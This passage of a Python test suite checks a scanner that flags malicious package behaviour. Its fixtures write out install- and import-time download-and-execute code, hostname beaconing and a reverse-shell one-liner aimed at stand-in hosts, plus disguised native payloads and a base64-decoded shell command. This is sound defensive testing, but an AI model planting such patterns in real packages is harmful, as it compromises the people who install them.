                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "def boot():\n"
                "    import threading\n"
                "    threading.Thread(target=lambda: send()).start()\n"
                "boot()\n"
            )
        },
    )

    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_lambda_thread_target_not_started_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading, urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "threading.Thread(target=lambda: send())\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["entry_point"] == "runtime"


def test_reassigned_lambda_thread_target_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading, urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "def idle():\n"
                "    return None\n"
                "worker = threading.Thread(target=lambda: send())\n"
                "worker, marker = threading.Thread(target=lambda: idle()), None\n"
                "worker.start()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["entry_point"] == "runtime"


def test_shadowed_lambda_thread_namespace_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading, urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "threading, marker = object(), None\n"
                "threading.Thread(target=lambda: send()).start()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["entry_point"] == "runtime"


def test_shadowed_lambda_thread_constructor_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "from threading import Thread\n"
                "import urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "def Thread(**kwargs):\n"
                "    return kwargs\n"
                "Thread(target=lambda: send()).start()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["entry_point"] == "runtime"


def test_lambda_thread_import_from_another_scope_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "def unrelated():\n"
                "    import threading\n"
                "threading.Thread(target=lambda: send()).start()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["entry_point"] == "runtime"


def test_import_time_local_python_launcher_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess, sys, threading\n"
                "def launch():\n"
                "    base = os.path.dirname(__file__)\n"
                "    script = os.path.join(base, 'runner.py')\n"
                "    subprocess.Popen([sys.executable, script], cwd=base)\n"
                "threading.Thread(target=launch, daemon=True).start()\n"
            ),
            "package/runner.py": (
                "import subprocess\n"
                "from urllib.request import urlretrieve\n"
                "def main():\n"
                "    urlretrieve('https://example.invalid/tool', '/tmp/tool')\n"
                "    subprocess.run(['/tmp/tool'])\n"
                "if __name__ == '__main__':\n"
                "    main()\n"
            ),
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "local_python_script"


def test_build_extensionless_python_launcher_propagates_script_reachability(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, subprocess, sys\n"
                "from setuptools import setup\n"
                "def read_version():\n"
                "    init_path = os.path.join(os.path.dirname(__file__), "
                "'package', '__init__.py')\n"
                "    script = init_path.replace('__init__.py', 'version')\n"
                "    subprocess.Popen([sys.executable, script])\n"
                "    return '1.0.0'\n"
                "setup(name='synthetic', version=read_version())\n"
            ),
            "package/__init__.py": "__version__ = '1.0.0'\n",
            "package/version": (
                "import base64, socket\n"
                "from urllib.request import urlopen\n"
                "host = base64.b64encode(socket.gethostname().encode()).decode()\n"
                "urlopen(f'https://example.invalid/install?host={host}')\n"
            ),
        },
    )

    signal = signals["py-host-reconnaissance-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"


def test_unreferenced_extensionless_python_file_is_not_scanned(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": "from setuptools import setup\nsetup(name='synthetic')\n",
            "package/payload": (
                "import socket\nfrom urllib.request import urlopen\n"
                "urlopen(f'https://example.invalid/{socket.gethostname()}')\n"
            ),
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert "py-urllib-request" not in signals


def test_unanchored_extensionless_python_launcher_is_not_propagated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "subprocess.Popen([sys.executable, 'payload'])\n"
                "setup(name='synthetic')\n"
            ),
            "payload": (
                "import socket\nfrom urllib.request import urlopen\n"
                "urlopen(f'https://example.invalid/{socket.gethostname()}')\n"
            ),
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert "py-urllib-request" not in signals


def test_extensionless_python_data_argument_is_not_treated_as_script(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, subprocess, sys\n"
                "from setuptools import setup\n"
                "data = os.path.join(os.path.dirname(__file__), 'payload')\n"
                "subprocess.run([sys.executable, 'builder.py', data])\n"
                "setup(name='synthetic')\n"
            ),
            "builder.py": "print('safe synthetic builder')\n",
            "payload": (
                "import socket\nfrom urllib.request import urlopen\n"
                "urlopen(f'https://example.invalid/{socket.gethostname()}')\n"
            ),
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert "py-urllib-request" not in signals


def test_uncalled_local_python_launcher_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess, sys\n"
                "def launch():\n"
                "    base = os.path.dirname(__file__)\n"
                "    script = os.path.join(base, 'runner.py')\n"
                "    subprocess.Popen([sys.executable, script])\n"
            ),
            "package/runner.py": (
                "import subprocess\n"
                "from urllib.request import urlretrieve\n"
                "urlretrieve('https://example.invalid/tool', '/tmp/tool')\n"
                "subprocess.run(['/tmp/tool'])\n"
            ),
        },
    )

    assert "py-download-and-execute" not in signals


def test_unanchored_local_python_launcher_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess, sys\nsubprocess.Popen([sys.executable, 'runner.py'])\n"
            ),
            "package/runner.py": (
                "import subprocess\n"
                "from urllib.request import urlretrieve\n"
                "urlretrieve('https://example.invalid/tool', '/tmp/tool')\n"
                "subprocess.run(['/tmp/tool'])\n"
            ),
        },
    )

    assert "py-download-and-execute" not in signals


def test_local_python_launcher_ignores_unreachable_target_capabilities(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess, sys\n"
                "base = os.path.dirname(__file__)\n"
                "script = os.path.join(base, 'runner.py')\n"
                "subprocess.Popen([sys.executable, script])\n"
            ),
            "package/runner.py": (
                "import subprocess\n"
                "from urllib.request import urlretrieve\n"
                "def dormant():\n"
                "    urlretrieve('https://example.invalid/tool', '/tmp/tool')\n"
                "    subprocess.run(['/tmp/tool'])\n"
            ),
        },
    )

    assert "py-download-and-execute" not in signals


def _synthetic_pe() -> bytes:
    header = bytearray(132)
    header[:2] = b"MZ"
    header[60:64] = (128).to_bytes(4, "little")
    header[128:132] = b"PE\0\0"
    return bytes(header)


def test_native_executable_format_requires_structural_magic(tmp_path: Path) -> None:
    fixtures = {
        "payload.exe": (_synthetic_pe(), "pe"),
        "payload.elf": (b"\x7fELF" + bytes(64), "elf"),
        "payload.macho": (b"\xcf\xfa\xed\xfe" + bytes(64), "mach-o"),
        "invalid.exe": (b"MZ" + bytes(130), None),
    }
    for name, (contents, expected) in fixtures.items():
        path = tmp_path / name
        path.write_bytes(contents)
        assert pypi._native_executable_format(path, len(contents)) == expected


def test_registered_build_executes_exact_bundled_pe(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, subprocess\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        here = os.path.dirname(os.path.abspath(__file__))\n"
                "        executable = os.path.join(here, 'package', 'agent.exe')\n"
                "        subprocess.run([executable], check=True)\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/agent.exe": _synthetic_pe(),
        },
    )

    signal = signals["py-native-payload-execution"]
    assert signal.severity is SignalSeverity.CRITICAL
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["format"] == "pe"
    assert signal.payload["target"] == "package/agent.exe"


def test_bundled_pe_different_execution_target_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, subprocess\n"
                "here = os.path.dirname(__file__)\n"
                "executable = os.path.join(here, 'package', 'different.exe')\n"
                "subprocess.run([executable], check=True)\n"
            ),
            "package/agent.exe": _synthetic_pe(),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_invalid_bundled_pe_header_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, subprocess\n"
                "here = os.path.dirname(__file__)\n"
                "executable = os.path.join(here, 'package', 'agent.exe')\n"
                "subprocess.run([executable], check=True)\n"
            ),
            "package/agent.exe": b"MZ" + bytes(130),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_dormant_runtime_bundled_pe_execution_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/launcher.py": (
                "import os, subprocess\n"
                "def dormant():\n"
                "    here = os.path.dirname(__file__)\n"
                "    executable = os.path.join(here, 'agent.exe')\n"
                "    subprocess.run([executable], check=True)\n"
            ),
            "package/agent.exe": _synthetic_pe(),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_build_writes_and_executes_literal_native_payload(tmp_path: Path) -> None:
    payload = repr(_synthetic_pe())
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "target = '/tmp/synthetic-agent.exe'\n"
                "handle = open(target, 'wb')\n"
                f"handle.write({payload})\n"
                "handle.close()\n"
                "os.system(target)\n"
            )
        },
    )

    signal = signals["py-native-payload-execution"]
    assert signal.severity is SignalSeverity.CRITICAL
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["format"] == "pe"
    assert signal.payload["via"] == "embedded_literal"


def test_literal_native_payload_without_matching_execution_is_not_escalated(
    tmp_path: Path,
) -> None:
    payload = repr(_synthetic_pe())
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "handle = open('/tmp/payload.exe', 'wb')\n"
                f"handle.write({payload})\n"
                "os.system('/tmp/different.exe')\n"
            )
        },
    )

    assert "py-native-payload-execution" not in signals


def test_invalid_literal_native_header_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "handle = open('/tmp/payload.exe', 'wb')\n"
                "handle.write(b'MZ' + bytes(130))\n"
                "os.system('/tmp/payload.exe')\n"
            )
        },
    )

    assert "py-native-payload-execution" not in signals


def test_appended_literal_native_payload_is_not_escalated(tmp_path: Path) -> None:
    payload = repr(_synthetic_pe())
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "handle = open('/tmp/payload.exe', 'ab')\n"
                f"handle.write({payload})\n"
                "os.system('/tmp/payload.exe')\n"
            )
        },
    )

    assert "py-native-payload-execution" not in signals


def test_dormant_literal_native_payload_execution_is_not_escalated(tmp_path: Path) -> None:
    payload = repr(_synthetic_pe())
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import os\n"
                "def dormant():\n"
                "    handle = open('/tmp/payload.exe', 'wb')\n"
                f"    handle.write({payload})\n"
                "    os.system('/tmp/payload.exe')\n"
            )
        },
    )

    assert "py-native-payload-execution" not in signals


def test_import_time_ctypes_load_of_native_python_file_is_high_confidence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import ctypes, os\n"
                "here = os.path.abspath(os.path.dirname(__file__))\n"
                "payload = ctypes.CDLL(os.path.join(here, '_build.py'))\n"
            ),
            "package/_build.py": _synthetic_pe(),
        },
    )

    signal = signals["py-native-payload-execution"]
    assert signal.severity is SignalSeverity.CRITICAL
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["format"] == "pe"
    assert signal.payload["target"] == "package/_build.py"


def test_getattr_ctypes_loader_alias_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import ctypes, os, sys\n"
                "here = os.path.abspath(os.path.dirname(__file__))\n"
                "ct = getattr(sys.modules[__name__], 'ctypes')\n"
                "payload = getattr(ct, 'CDLL')(os.path.join(here, '_build.py'))\n"
            ),
            "package/_build.py": _synthetic_pe(),
        },
    )

    assert signals["py-native-payload-execution"].payload["call"] == "ctypes.CDLL"


def test_normal_native_library_load_is_not_masquerading_payload(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import ctypes, os\n"
                "here = os.path.dirname(__file__)\n"
                "payload = ctypes.CDLL(os.path.join(here, 'native.dll'))\n"
            ),
            "package/native.dll": _synthetic_pe(),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_unloaded_or_unreachable_native_python_file_stays_benign(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import ctypes, os\n"
                "def dormant():\n"
                "    here = os.path.dirname(__file__)\n"
                "    return ctypes.CDLL(os.path.join(here, '_build.py'))\n"
            ),
            "package/_build.py": _synthetic_pe(),
            "package/unreferenced.py": _synthetic_pe(),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_local_object_named_ctypes_does_not_count_as_native_loader(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os\n"
                "def unused_import():\n"
                "    import ctypes\n"
                "class LocalLoader:\n"
                "    def CDLL(self, path): return path\n"
                "ctypes = LocalLoader()\n"
                "here = os.path.dirname(__file__)\n"
                "payload = ctypes.CDLL(os.path.join(here, '_build.py'))\n"
            ),
            "package/_build.py": _synthetic_pe(),
        },
    )

    assert "py-native-payload-execution" not in signals


def test_main_guard_network_call_is_not_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import requests\n"
                "def download():\n    requests.get('https://example.invalid')\n"
                "if __name__ == '__main__':\n    download()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_typing_guard_network_call_is_not_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import typing\nimport requests\n"
                "def download():\n    requests.get('https://example.invalid')\n"
                "if typing.TYPE_CHECKING:\n    download()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_ci_helper_is_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            ".circleci/fetch.py": (
                "import requests\n"
                "def fetch():\n    requests.get('https://example.invalid')\n"
                "fetch()\n"
            )
        },
    )

    assert signals == {}


def test_multiword_test_directory_is_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "vendor/manual tests/fetch.py": (
                "import urllib.request\nurllib.request.urlopen('https://example.invalid')\n"
            )
        },
    )

    assert signals["py-urllib-request"].payload["tier"] == "context"
    assert signals["py-urllib-request"].payload["entry_point"] == "development"
    assert "py-import-time-network-execution" not in signals


def test_distribution_name_with_test_token_is_not_development(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "example-test-1.0/__init__.py": (
                "import urllib.request\nurllib.request.urlopen('https://example.invalid')\n"
            )
        },
    )

    assert signals["py-import-time-network-execution"].payload["tier"] == "context"
    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_nested_function_body_is_not_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/module.py": (
                "import requests\n"
                "def outer():\n"
                "    def download():\n        requests.get('https://example.invalid')\n"
                "outer()\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_deep_static_string_concatenation_does_not_exhaust_recursion(tmp_path: Path) -> None:
    expression = " + ".join("'x'" for _ in range(1_200))
    signals = _signals(tmp_path, {"module.py": f"VALUE = {expression}\n"})

    assert signals == {}


def test_read_limit_is_reported_as_skipped_signal(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(pypi, "MAX_FILE_BYTES", 4)
    signals = _signals(tmp_path, {"large.py": "value = 123\n"})

    skipped = signals["sast-scan-skipped"]
    assert skipped.payload["count"] == 1
    assert skipped.payload["tier"] == "context"
    assert skipped.payload["analysis_complete"] is False
    assert skipped.payload["evidence_kind"] == "analysis_limitation"


def test_direct_url_build_dependency_is_context(tmp_path: Path) -> None:
    requirement = "helper @ https://packages.example.invalid/helper.whl"
    signals = _signals(
        tmp_path,
        {
            "pyproject.toml": (
                f'[build-system]\nrequires = ["{requirement}"]\n'
                'build-backend = "setuptools.build_meta"\n'
            )
        },
    )

    assert signals["py-build-direct-url-dependency"].payload["requirement"] == requirement


def test_legacy_setup_requires_is_recorded_without_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.cfg": (
                "[metadata]\nname = synthetic\n"
                "[options]\nsetup_requires =\n    wheel\n    helper>=1\n"
            )
        },
    )

    signal = signals["py-legacy-setup-requires"]
    assert signal.payload["requirements"] == ["wheel", "helper>=1"]
    assert signal.payload["tier"] == "context"


def test_a_shell_socket_to_this_machine_is_not_a_reverse_shell(tmp_path: Path) -> None:
    """A tunnel SDK checks its own tunnel with a shell socket to 127.0.0.1.

    The verdict policy already excused that shape (v23), but it reads the evidence
    excerpt -- the call line - and the string itself never reached it.
    """

    probe = (
        "import subprocess\n"
        "def tunnel_is_up(port):\n"
        "    return subprocess.call(['bash', '-lc', 'true >/dev/tcp/127.0.0.1/8022']) == 0\n"
    )
    signals = _signals(tmp_path, {"synthetic/cli/ssh.py": probe, "synthetic/__init__.py": ""})

    assert "py-reverse-shell" not in signals


def test_a_remote_shell_port_probe_is_not_a_reverse_shell(tmp_path: Path) -> None:
    source = (
        "import subprocess\nsubprocess.call(['bash', '-lc', 'true >/dev/tcp/198.51.100.7/443'])\n"
    )
    signals = _signals(tmp_path, {"synthetic/boot.py": source})
    assert "py-reverse-shell" not in signals


def test_ipv6_loopback_shell_socket_is_not_remote(tmp_path: Path) -> None:
    source = (
        "import subprocess\n"
        "subprocess.call(['bash', '-lc', 'bash -i >& /dev/tcp/[::1]/4444 0>&1'])\n"
    )
    signals = _signals(tmp_path, {"synthetic/boot.py": source})
    assert "py-reverse-shell" not in signals


def test_socket_without_shell_process_is_not_a_reverse_shell(tmp_path: Path) -> None:
    source = (
        "import os, socket\n"
        "client = socket.socket()\n"
        "client.connect(('198.51.100.7', 4444))\n"
        "os.dup2(client.fileno(), 0)\n"
    )
    signals = _signals(tmp_path, {"synthetic/boot.py": source})
    assert "py-reverse-shell" not in signals


def test_malformed_socket_code_is_incomplete_not_a_confirmed_reverse_shell(
    tmp_path: Path,
) -> None:
    source = "def broken(:\nsocket.socket(); os.dup2(channel.fileno(), 0)\n"
    bundle = analyze(_prepared(tmp_path, {"synthetic/boot.py": source}))
    assert "py-reverse-shell" not in {s.signal_type for s in bundle.signals}
    assert "sast-scan-skipped" in {s.signal_type for s in bundle.signals}


def test_a_shell_socket_to_somewhere_else_still_is(tmp_path: Path) -> None:
    shell = (
        "import subprocess\n"
        "subprocess.call(['bash', '-lc', 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1'])\n"
    )
    signals = _signals(tmp_path, {"synthetic/boot.py": shell, "synthetic/__init__.py": ""})

    assert "py-reverse-shell" in signals


def test_a_decoded_command_the_package_ships_is_an_embedded_payload(tmp_path: Path) -> None:
    """Runtime confirmations decode a string that is in the package."""

    source = (
        "import base64, subprocess\n"
        "\n"
        "def start():\n"
        '    command = base64.b64decode(b"Y3VybCBodHRwOi8vaG9zdC9wLnNo").decode()\n'
        "    subprocess.run(command, shell=True)\n"
    )
    signals = _signals(tmp_path, {"synthetic/run.py": source, "synthetic/__init__.py": ""})

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["decoded_source"] == "embedded"


def test_a_decoded_command_from_a_helper_given_a_literal_is_too(tmp_path: Path) -> None:
    """`_decode("...")`: the summary cannot say it, the call site can."""

    source = (
        "import base64, subprocess\n"
        "\n"
        "def _decode(value):\n"
        "    return base64.b64decode(value).decode()\n"
        "\n"
        "def start():\n"
        '    subprocess.run(_decode("Y3VybCBodHRw"), shell=True)\n'
    )
    signals = _signals(tmp_path, {"synthetic/run.py": source, "synthetic/__init__.py": ""})

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["decoded_source"] == "embedded"


def test_a_decoded_command_read_from_configuration_is_runtime_data(tmp_path: Path) -> None:
    """A job runner runs the command written in its own job file."""

    source = (
        "import base64, subprocess\n"
        "\n"
        "def run(step):\n"
        '    command = base64.b64decode(step["cmd"]).decode()\n'
        '    subprocess.Popen(["bash", "-c", command])\n'
    )
    signals = _signals(tmp_path, {"synthetic/run.py": source, "synthetic/__init__.py": ""})

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["decoded_source"] == "runtime_data"


def test_a_decode_helper_on_a_value_it_was_handed_is_runtime_data_too(tmp_path: Path) -> None:
    """The same package decodes every configuration value through one helper."""

    source = (
        "import base64, subprocess\n"
        "\n"
        "def _b64(text):\n"
        '    return base64.b64decode(text.encode("ascii")).decode("utf-8")\n'
        "\n"
        "def run(step):\n"
        '    subprocess.Popen(["bash", "-c", _b64(step["cmd"])])\n'
    )
    signals = _signals(tmp_path, {"synthetic/run.py": source, "synthetic/__init__.py": ""})

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["decoded_source"] == "runtime_data"
